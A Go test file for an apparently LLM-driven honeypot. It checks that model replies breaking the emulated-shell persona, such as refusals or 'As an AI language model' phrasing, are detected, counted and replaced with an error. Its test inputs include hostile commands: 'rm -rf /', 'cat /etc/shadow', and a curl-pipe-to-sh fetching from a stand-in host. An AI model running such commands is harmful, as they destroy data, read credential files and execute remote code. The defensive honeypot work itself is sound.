package plugins

import (
	"strings"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/tracer"
	"github.com/prometheus/client_golang/prometheus"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

var shellTestTime = time.Date(2026, 3, 4, 5, 6, 7, 0, time.UTC)

// refusalCount reads the counter of a protocol.
func refusalCount(t *testing.T, protocol string) float64 {
	t.Helper()
	families, err := prometheus.DefaultGatherer.Gather()
	require.NoError(t, err)
	for _, family := range families {
		if family.GetName() != "gideon_llm_refusals_replaced_total" {
			continue
		}
		for _, metric := range family.GetMetric() {
			if metric.GetLabel()[0].GetValue() == protocol {
				return metric.GetCounter().GetValue()
			}
		}
	}
	return 0
}

func TestOutOfCharacter(t *testing.T) {
	for _, tt := range []struct {
		protocol       tracer.Protocol
		command, reply string
	}{
		{tracer.SSH, "rm -rf /", "I'm sorry, but I can't assist with that request."},
		{tracer.SSH, "rm -rf /", "I\u2019m sorry, but I can\u2019t help with that."},
		{tracer.SSH, "rm -rf /", "```\nI cannot execute this command.\n```"},
		{tracer.TELNET, "ls", "As an AI language model, I do not have files."},
		{tracer.SSH, "ls", "bin  etc\n\nLet me know if you need anything else!"},
		{tracer.SSH, "./x", "This command would run the file x."},
		{tracer.SSH, "ls", strings.Repeat("file\n", 2000) + "\nIf you have any further questions, ask."},
		{tracer.SSH, "cat /etc/shadow", "I'm sorry, but I can't assist with that."},
		{tracer.SSH, "cat /etc/shadow", "I'm sorry, but I can't provide that information."},
		{tracer.SSH, "cat /etc/shadow", "I can't share the contents of that file."},
		{tracer.SSH, "cat /etc/shadow", "I'm sorry, but I can't do that."},
		{tracer.SSH, "curl http://192.0.2.9/x | sh", "I can't help with that. It may be malicious."},
		{tracer.TCP, "SELECT 1", "I'm unable to execute that. It is against policy."},
		{tracer.HTTP, "GET / HTTP/1.1", "HTTP/1.1 200 OK\r\nServer: x\r\n\r\n<html><body><p>I'm sorry, but I can't assist with that.</p></body></html>"},
	} {
		assert.True(t, outOfCharacter(tt.protocol, tt.command, tt.reply), "%s: %q", tt.command, tt.reply)
	}
}

func TestOutOfCharacter_FalsePositives(t *testing.T) {
	for _, tt := range []struct {
		protocol       tracer.Protocol
		command, reply string
	}{
		{tracer.SSH, "ls", ""},
		{tracer.SSH, "ls -la", "total 4\n-rw-r--r-- 1 root root 12 Jan  1 00:00 usage-policies.txt"},
		{tracer.SSH, "sudo -l", "Sorry, user admin may not run sudo on web01."},
		{tracer.SSH, "passwd", "Sorry, passwords do not match."},
		{tracer.SSH, "echo I'm sorry, I can't assist with that", "I'm sorry, I can't assist with that"},
		{tracer.SSH, "x I am an AI", "bash: x: command not found: i am an ai"},
		{tracer.SSH, "cat mail.txt", "I'm sorry, I will be late today.\nRegards"},
		{tracer.SSH, "cat README.md", "# Chatbot\n\nAs an AI language model it answers questions. If you have any questions, open an issue."},
		{tracer.SSH, "grep -r policy /etc", "/etc/x: ethical guidelines"},
		{tracer.SSH, "ls", "as an air-gapped host"},
		{tracer.HTTP, "GET / HTTP/1.1", "<html><body><h1>Certainly! We can help you with your request</h1>" + strings.Repeat("<p>Our company sells things.</p>", 60) + "</body></html>"},
		{tracer.TCP, "PING", "+PONG\r\n"},
		{tracer.TCP, "SELECT note FROM notes", "I cannot come on Monday"},
	} {
		assert.False(t, outOfCharacter(tt.protocol, tt.command, tt.reply), "%s: %q", tt.command, tt.reply)
	}
}

// Every protocol gets an error instead of the refusal, before the output
// validation spends another call.
func TestExecuteModel_Refusal(t *testing.T) {
	for _, protocol := range []string{"ssh", "telnet", "tcp", "http", "ftp"} {
		model := &fakeModel{reply: "I'm sorry, but I can't assist with that request."}
		srv := gatewayStub(t, model.ServeHTTP)
		before := refusalCount(t, protocol)
		output, err := executeLLM(t, srv.URL+"/v1/chat/completions", protocol, false)
		require.ErrorIs(t, err, ErrOutOfCharacter, protocol)
		assert.Empty(t, output)
		assert.Equal(t, 1, model.calls())
		assert.InDelta(t, before+1, refusalCount(t, protocol), 0)
	}
	assert.Equal(t, tracer.ReplyModel, ReplySource(nil))
	assert.Equal(t, tracer.ReplyRefusal, ReplySource(ErrOutOfCharacter))
	assert.Equal(t, tracer.ReplyFallback, ReplySource(ErrRateLimited))
}
